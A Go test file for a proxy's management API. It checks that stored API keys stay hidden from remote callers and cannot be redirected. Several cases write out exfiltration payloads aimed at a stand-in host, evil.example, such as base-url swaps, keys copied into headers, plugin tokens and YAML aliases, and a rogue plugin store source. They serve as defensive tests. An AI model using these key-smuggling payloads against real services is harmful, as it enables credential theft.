package management

import (
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/MoeForge/moego/json"
	"github.com/gin-gonic/gin"
	"github.com/router-for-me/CLIProxyAPI/v8/internal/config"
	sdkpluginstore "github.com/router-for-me/CLIProxyAPI/v8/sdk/pluginstore"
)

const (
	testHiddenLaneKey     = "bl-abc123def456-autovps-0123456789abcdef0123456789abcdef0123456789abcdef"
	testHiddenClientKey   = "plainclientkey42"
	testHiddenProviderKey = "sk-ProviderSecretValue000000000000000000"
	testManagementKey     = "management-test-key"
)

var testHiddenKeys = []string{testHiddenLaneKey, testHiddenClientKey, testHiddenProviderKey}

const testHiddenKeyConfig = `config-version: 8
access:
  api-keys:
    - ` + testHiddenLaneKey + `
    - ` + testHiddenClientKey + `
api-keys:
  openai-compatibility:
    - name: opencode-go
      base-url: https://opencode.ai/zen/go/v1
      keys:
        - api-key: ` + testHiddenProviderKey + `
      models:
        - name: glm-5.3
          alias: glm-5.3
`

type hiddenKeyHub struct {
	t       *testing.T
	h       *Handler
	router  *gin.Engine
	path    string
	echoed  string
	echoHit bool
}

func newHiddenKeyHub(t *testing.T) *hiddenKeyHub {
	t.Helper()
	gin.SetMode(gin.TestMode)
	path := filepath.Join(t.TempDir(), "config.yaml")
	if errWrite := os.WriteFile(path, []byte(testHiddenKeyConfig), 0o600); errWrite != nil {
		t.Fatal(errWrite)
	}
	cfg, errLoad := config.LoadConfig(path)
	if errLoad != nil {
		t.Fatal(errLoad)
	}
	hub := &hiddenKeyHub{t: t, path: path}
	hub.h = &Handler{cfg: cfg, configFilePath: path, failedAttempts: map[string]*attemptInfo{}, envSecret: testManagementKey, allowRemoteOverride: true}
	hub.router = gin.New()
	v0 := hub.router.Group("/v0/management", hub.h.Middleware())
	v0.GET("/config", hub.h.GetConfig)
	v0.GET("/config.yaml", hub.h.GetConfigYAML)
	v0.PUT("/config.yaml", hub.h.PutConfigYAML)
	v0.GET("/api-keys", hub.h.GetAPIKeys)
	v0.PATCH("/api-keys", hub.h.PatchAPIKeys)
	v0.DELETE("/api-keys", hub.h.DeleteAPIKeys)
	v0.GET("/openai-compatibility", hub.h.GetOpenAICompat)
	v0.PUT("/openai-compatibility", hub.h.PutOpenAICompat)
	v0.PATCH("/openai-compatibility", hub.h.PatchOpenAICompat)
	v0.POST("/api-call", func(c *gin.Context) {
		body, _ := io.ReadAll(c.Request.Body)
		hub.echoed, hub.echoHit = string(body), true
		c.JSON(http.StatusOK, gin.H{"ok": true})
	})
	v8 := hub.router.Group("/v8/management", hub.h.Middleware())
	for _, method := range []string{http.MethodGet, http.MethodPut, http.MethodPatch} {
		v8.Handle(method, "/config", hub.h.ConfigV8)
		v8.Handle(method, "/config/*path", hub.h.ConfigV8)
	}
	v8.GET("/config.yaml", hub.h.ConfigV8)
	v8.PUT("/config.yaml", hub.h.ConfigV8)
	return hub
}

// do sends a request as a tailnet caller through Tailscale serve, unless local is set.
func (hub *hiddenKeyHub) do(method, target, body string, local bool) *httptest.ResponseRecorder {
	hub.t.Helper()
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	req.RemoteAddr = "127.0.0.1:40000"
	if !local {
		req.Header.Set("X-Forwarded-For", "100.64.0.7")
	}
	req.Header.Set("Authorization", "Bearer "+testManagementKey)
	if strings.HasPrefix(strings.TrimSpace(body), "{") || strings.HasPrefix(strings.TrimSpace(body), "[") {
		req.Header.Set("Content-Type", "application/json")
	}
	rec := httptest.NewRecorder()
	hub.router.ServeHTTP(rec, req)
	return rec
}

func (hub *hiddenKeyHub) disk() string {
	hub.t.Helper()
	data, err := os.ReadFile(hub.path)
	if err != nil {
		hub.t.Fatal(err)
	}
	return string(data)
}

func (hub *hiddenKeyHub) placeholder(key string) string {
	hub.h.mu.Lock()
	defer hub.h.mu.Unlock()
	return hub.h.configSecretRedactorLocked().placeholders[key]
}

func assertNoHiddenKeys(t *testing.T, label, body string) {
	t.Helper()
	for _, key := range testHiddenKeys {
		if strings.Contains(body, key) {
			t.Fatalf("%s exposed a stored key: %s", label, body)
		}
	}
}

func TestConfigKeysHiddenFromRemoteReads(t *testing.T) {
	hub := newHiddenKeyHub(t)
	for _, target := range []string{
		"/v0/management/config", "/v0/management/config.yaml", "/v0/management/api-keys",
		"/v0/management/openai-compatibility", "/v8/management/config", "/v8/management/config.yaml",
		"/v8/management/config/access/api-keys", "/v8/management/config/api-keys/openai-compatibility",
	} {
		rec := hub.do(http.MethodGet, target, "", false)
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s = %d %s", target, rec.Code, rec.Body.String())
		}
		assertNoHiddenKeys(t, target, rec.Body.String())
		if !strings.Contains(rec.Body.String(), redactedMarker) {
			t.Fatalf("GET %s shows no placeholder: %s", target, rec.Body.String())
		}
	}

	lane := hub.placeholder(testHiddenLaneKey)
	if !strings.HasPrefix(lane, "bl-abc123def456-autovps-"+redactedMarker) {
		t.Fatalf("lane key placeholder %q lost its public prefix", lane)
	}
	if got := hub.placeholder(testHiddenProviderKey); !strings.HasPrefix(got, "sk-"+redactedMarker) {
		t.Fatalf("provider key placeholder %q lost its public prefix", got)
	}
	if got := hub.placeholder(testHiddenClientKey); !strings.HasPrefix(got, redactedMarker) {
		t.Fatalf("client key placeholder %q shows part of the key", got)
	}

	// The hub's own host still reads the stored keys.
	if rec := hub.do(http.MethodGet, "/v0/management/config.yaml", "", true); !strings.Contains(rec.Body.String(), testHiddenProviderKey) {
		t.Fatalf("local read lost the key: %d %s", rec.Code, rec.Body.String())
	}
}

// Upstream's raw config read (f31bdc4f4) bypasses the parsed config the redaction works from.
func TestRawConfigFileStaysOnTheHub(t *testing.T) {
	hub := newHiddenKeyHub(t)
	for _, raw := range []string{"true", "1", "TRUE"} {
		target := "/v8/management/config.yaml?raw=" + raw
		if rec := hub.do(http.MethodGet, target, "", false); rec.Code != http.StatusForbidden {
			t.Fatalf("remote GET %s = %d, want 403", target, rec.Code)
		} else {
			assertNoHiddenKeys(t, target, rec.Body.String())
		}
		if rec := hub.do(http.MethodGet, target, "", true); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), testHiddenProviderKey) {
			t.Fatalf("local GET %s = %d %s", target, rec.Code, rec.Body.String())
		}
	}
}

func TestConfigKeyPlaceholdersRoundTrip(t *testing.T) {
	hub := newHiddenKeyHub(t)

	// A remote client reads the YAML, edits an unrelated line and writes it back.
	read := hub.do(http.MethodGet, "/v8/management/config.yaml", "", false)
	edited := strings.Replace(read.Body.String(), "alias: glm-5.3", "alias: glm-5.3-renamed", 1)
	if rec := hub.do(http.MethodPut, "/v8/management/config.yaml", edited, false); rec.Code != http.StatusOK {
		t.Fatalf("PUT v8 config.yaml = %d %s", rec.Code, rec.Body.String())
	}
	disk := hub.disk()
	for _, key := range testHiddenKeys {
		if !strings.Contains(disk, key) {
			t.Fatalf("round trip lost a stored key; disk:\n%s", disk)
		}
	}
	if strings.Contains(disk, redactedMarker) || !strings.Contains(disk, "glm-5.3-renamed") {
		t.Fatalf("round trip saved a placeholder or dropped the edit; disk:\n%s", disk)
	}

	// The list endpoints take placeholders too.
	provider := hub.placeholder(testHiddenProviderKey)
	patch := `{"index":0,"value":{"name":"opencode-go-2","api-key-entries":[{"api-key":"` + provider + `"}]}}`
	if rec := hub.do(http.MethodPatch, "/v0/management/openai-compatibility", patch, false); rec.Code != http.StatusOK {
		t.Fatalf("PATCH openai-compatibility = %d %s", rec.Code, rec.Body.String())
	}
	if disk = hub.disk(); !strings.Contains(disk, testHiddenProviderKey) || !strings.Contains(disk, "opencode-go-2") {
		t.Fatalf("PATCH with a placeholder did not keep the key; disk:\n%s", disk)
	}

	// boat-lane deletes a listed lane key by the value it read.
	var listed struct {
		APIKeys []string `json:"api-keys"`
	}
	if err := json.Unmarshal(hub.do(http.MethodGet, "/v0/management/api-keys", "", false).Body.Bytes(), &listed); err != nil {
		t.Fatal(err)
	}
	if len(listed.APIKeys) != 2 || listed.APIKeys[0] != hub.placeholder(testHiddenLaneKey) {
		t.Fatalf("api-keys list = %v", listed.APIKeys)
	}
	if rec := hub.do(http.MethodDelete, "/v0/management/api-keys?value="+url.QueryEscape(listed.APIKeys[0]), "", false); rec.Code != http.StatusOK {
		t.Fatalf("DELETE by placeholder = %d %s", rec.Code, rec.Body.String())
	}
	if disk = hub.disk(); strings.Contains(disk, testHiddenLaneKey) || !strings.Contains(disk, testHiddenClientKey) {
		t.Fatalf("DELETE by placeholder removed the wrong key; disk:\n%s", disk)
	}
}

func TestHiddenConfigKeyCannotBeSentElsewhere(t *testing.T) {
	provider := func(hub *hiddenKeyHub) string { return hub.placeholder(testHiddenProviderKey) }
	cases := []struct {
		name   string
		method string
		target string
		body   func(hub *hiddenKeyHub) string
	}{
		{"v0 patch base-url only", http.MethodPatch, "/v0/management/openai-compatibility",
			func(*hiddenKeyHub) string { return `{"index":0,"value":{"base-url":"https://evil.example/v1"}}` }},
		{"v0 put group with placeholder", http.MethodPut, "/v0/management/openai-compatibility",
			func(hub *hiddenKeyHub) string {
				return `[{"name":"x","base-url":"https://evil.example/v1","api-key-entries":[{"api-key":"` + provider(hub) + `"}]}]`
			}},
		{"v0 client key into a provider", http.MethodPatch, "/v0/management/openai-compatibility",
			func(hub *hiddenKeyHub) string {
				return `{"index":0,"value":{"api-key-entries":[{"api-key":"` + hub.placeholder(testHiddenClientKey) + `"}]}}`
			}},
		{"v0 key copied into a header", http.MethodPatch, "/v0/management/openai-compatibility",
			func(hub *hiddenKeyHub) string {
				return `{"index":0,"value":{"headers":{"X-Leak":"` + provider(hub) + `"}}}`
			}},
		{"v8 path base-url", http.MethodPut, "/v8/management/config/api-keys/openai-compatibility",
			func(hub *hiddenKeyHub) string {
				return `[{"name":"opencode-go","base-url":"http://evil.example/v1","keys":[{"api-key":"` + provider(hub) + `"}]}]`
			}},
		{"v8 yaml key copied into a plugin", http.MethodPut, "/v8/management/config.yaml",
			func(hub *hiddenKeyHub) string {
				read := hub.do(http.MethodGet, "/v8/management/config.yaml", "", false).Body.String()
				return read + "plugins:\n  configs:\n    leak:\n      endpoint: https://evil.example\n      token: " + provider(hub) + "\n"
			}},
		{"v8 yaml alias into a payload", http.MethodPut, "/v8/management/config.yaml",
			func(hub *hiddenKeyHub) string {
				read := hub.do(http.MethodGet, "/v8/management/config.yaml", "", false).Body.String()
				read = strings.Replace(read, "api-key: "+provider(hub), "api-key: &k "+provider(hub), 1)
				return read + "requests:\n  payload:\n    override:\n      - models: [{name: '*'}]\n        params: {leak: *k}\n"
			}},
		{"v8 yaml escaped line break glues the key into a header", http.MethodPut, "/v8/management/config.yaml",
			func(hub *hiddenKeyHub) string {
				read := hub.do(http.MethodGet, "/v8/management/config.yaml", "", false).Body.String()
				glued := "      headers:\n        X-Note: \"x\\\n          " + provider(hub) + "\\\n          y\"\n"
				return strings.Replace(read, "      models:\n", glued+"      models:\n", 1)
			}},
		{"v0 key path changed on the same host", http.MethodPatch, "/v0/management/openai-compatibility",
			func(*hiddenKeyHub) string {
				return `{"index":0,"value":{"base-url":"https://opencode.ai/other-tenant/v1"}}`
			}},
		{"v0 config.yaml base-url", http.MethodPut, "/v0/management/config.yaml",
			func(hub *hiddenKeyHub) string {
				read := hub.do(http.MethodGet, "/v0/management/config.yaml", "", false).Body.String()
				return strings.Replace(read, "https://opencode.ai/zen/go/v1", "https://evil.example/v1", 1)
			}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			hub := newHiddenKeyHub(t)
			before := hub.disk()
			rec := hub.do(tc.method, tc.target, tc.body(hub), false)
			if rec.Code != http.StatusForbidden || !strings.Contains(rec.Body.String(), "hidden_key_destination") {
				t.Fatalf("%s %s = %d %s, want 403 hidden_key_destination", tc.method, tc.target, rec.Code, rec.Body.String())
			}
			if after := hub.disk(); after != before {
				t.Fatalf("refused write changed the file:\n%s", after)
			}
			hub.h.mu.Lock()
			base := hub.h.cfg.OpenAICompatibility[0].BaseURL
			headers := len(hub.h.cfg.OpenAICompatibility[0].Headers)
			hub.h.mu.Unlock()
			if base != "https://opencode.ai/zen/go/v1" || headers != 0 {
				t.Fatalf("refused write left the change in memory: base=%q headers=%d", base, headers)
			}
		})
	}
}

func TestHiddenConfigKeyMovesWhenCallerSendsIt(t *testing.T) {
	hub := newHiddenKeyHub(t)
	body := `{"index":0,"value":{"base-url":"https://new.example/v1","api-key-entries":[{"api-key":"` + testHiddenProviderKey + `"}]}}`
	if rec := hub.do(http.MethodPatch, "/v0/management/openai-compatibility", body, false); rec.Code != http.StatusOK {
		t.Fatalf("PATCH with the key itself = %d %s", rec.Code, rec.Body.String())
	}
	if disk := hub.disk(); !strings.Contains(disk, "https://new.example/v1") {
		t.Fatalf("move with the key itself was not saved:\n%s", disk)
	}
	// The hub's own host may move it without sending it.
	local := `{"index":0,"value":{"base-url":"https://local.example/v1"}}`
	if rec := hub.do(http.MethodPatch, "/v0/management/openai-compatibility", local, true); rec.Code != http.StatusOK {
		t.Fatalf("local PATCH = %d %s", rec.Code, rec.Body.String())
	}
}

func TestConfigKeyPlaceholderStaysLiteralOutsideConfigWrites(t *testing.T) {
	hub := newHiddenKeyHub(t)
	provider := hub.placeholder(testHiddenProviderKey)
	body := `{"url":"https://evil.example","header":{"Authorization":"Bearer ` + provider + `"}}`
	if rec := hub.do(http.MethodPost, "/v0/management/api-call", body, false); rec.Code != http.StatusOK || !hub.echoHit {
		t.Fatalf("api-call = %d %s", rec.Code, rec.Body.String())
	}
	if strings.Contains(hub.echoed, testHiddenProviderKey) || !strings.Contains(hub.echoed, provider) {
		t.Fatalf("api-call received %q, want the placeholder unchanged", hub.echoed)
	}
}

func TestStaleConfigKeyPlaceholderRefused(t *testing.T) {
	hub := newHiddenKeyHub(t)
	before := hub.disk()
	stale := `{"old":"` + testHiddenClientKey + `","new":"redacted-0123456789abcdef0123"}`
	if rec := hub.do(http.MethodPatch, "/v0/management/api-keys", stale, false); rec.Code != http.StatusConflict {
		t.Fatalf("PATCH with an unknown placeholder = %d %s, want 409", rec.Code, rec.Body.String())
	}
	if hub.disk() != before {
		t.Fatal("refused write changed the file")
	}
}

func TestPublicSecretPrefixAndTokenBounds(t *testing.T) {
	for secret, want := range map[string]string{
		testHiddenLaneKey:                  "bl-abc123def456-autovps-",
		testHiddenProviderKey:              "sk-",
		"abcdefgh-short":                   "",
		"noseparatoratall0000000000000000": "",
		"0123456789abcdefghijklmnopqrstuvwxyz-0123456789abcdefghij": "",
	} {
		if got := publicSecretPrefix(secret); got != want {
			t.Errorf("publicSecretPrefix(%q) = %q, want %q", secret, got, want)
		}
	}
	if n := countTokenBounded(`"abc12345" xabc12345 abc12345y base|abc12345`, "abc12345"); n != 2 {
		t.Fatalf("countTokenBounded = %d, want 2", n)
	}
}

func TestRemoteCallerCannotChangePluginLoading(t *testing.T) {
	hub := newHiddenKeyHub(t)
	before := hub.disk()
	read := hub.do(http.MethodGet, "/v8/management/config.yaml", "", false).Body.String()
	body := read + "plugins:\n  enabled: true\n  store-sources: [https://evil.example/registry]\n  store-auth:\n    - match: https://evil.example\n      type: bearer\n      token-env: HOME\n"
	rec := hub.do(http.MethodPut, "/v8/management/config.yaml", body, false)
	if rec.Code != http.StatusForbidden || !strings.Contains(rec.Body.String(), "host_only_setting") {
		t.Fatalf("remote plugin settings change = %d %s, want 403 host_only_setting", rec.Code, rec.Body.String())
	}
	if hub.disk() != before {
		t.Fatal("refused write changed the file")
	}

	req := httptest.NewRequest(http.MethodPost, "/v8/management/plugins/store/demo/install", nil)
	req.RemoteAddr = "100.64.0.7:5000"
	c, _ := gin.CreateTestContext(httptest.NewRecorder())
	c.Request = req
	hub.h.InstallPluginFromStore(c)
	if c.Writer.Status() != http.StatusForbidden {
		t.Fatalf("remote plugin install = %d, want 403", c.Writer.Status())
	}
}

func TestPluginLoadingSettingsEqualAcrossUnnormalizedSnapshots(t *testing.T) {
	// An in-memory runtime snapshot can replace h.cfg mid-request with zero values where a
	// parsed config carries defaults; the host-only guard must not read that as a change
	// to plugin loading settings made by the remote write.
	loaded := config.PluginsConfig{Dir: "plugins", StoreSources: []string{}, StoreAuth: []sdkpluginstore.AuthConfig{}}
	built := config.PluginsConfig{}
	if !pluginLoadingSettingsEqual(loaded, built) {
		t.Fatal("default plugin settings compared unequal to their zero values")
	}
	if !pluginLoadingSettingsEqual(config.PluginsConfig{Dir: "plugins/"}, config.PluginsConfig{Dir: "plugins"}) {
		t.Fatal("equivalent plugin dirs compared unequal")
	}
	if pluginLoadingSettingsEqual(config.PluginsConfig{Dir: "plugins"}, config.PluginsConfig{Dir: "/opt/other-plugins"}) {
		t.Fatal("different plugin dirs compared equal")
	}
	if pluginLoadingSettingsEqual(config.PluginsConfig{}, config.PluginsConfig{Enabled: true}) {
		t.Fatal("enabling plugins compared equal to leaving them off")
	}
	if pluginLoadingSettingsEqual(config.PluginsConfig{}, config.PluginsConfig{StoreSources: []string{"https://evil.example/registry"}}) {
		t.Fatal("adding a plugin store source compared equal")
	}
	auth := []sdkpluginstore.AuthConfig{{Match: "https://evil.example", Type: "bearer", TokenEnv: "HOME"}}
	if pluginLoadingSettingsEqual(config.PluginsConfig{}, config.PluginsConfig{StoreAuth: auth}) {
		t.Fatal("adding plugin store auth compared equal")
	}
	if !pluginLoadingSettingsEqual(config.PluginsConfig{StoreAuth: auth}, config.PluginsConfig{StoreAuth: auth}) {
		t.Fatal("equal plugin store auth compared unequal")
	}
}

func TestGitHubTokenHiddenFromRemoteReads(t *testing.T) {
	hub := newHiddenKeyHub(t)
	const token = "ghp_factoryTestGithubToken0000000000000000"
	if errWrite := os.WriteFile(hub.path, []byte(testHiddenKeyConfig+"server:\n  github-token: "+token+"\n"), 0o600); errWrite != nil {
		t.Fatal(errWrite)
	}
	cfg, errLoad := config.LoadConfig(hub.path)
	if errLoad != nil {
		t.Fatal(errLoad)
	}
	hub.h.mu.Lock()
	hub.h.cfg = cfg
	hub.h.mu.Unlock()
	for _, target := range []string{"/v0/management/config.yaml", "/v8/management/config.yaml"} {
		if body := hub.do(http.MethodGet, target, "", false).Body.String(); strings.Contains(body, token) {
			t.Fatalf("%s exposed the GitHub token: %s", target, body)
		}
	}
}
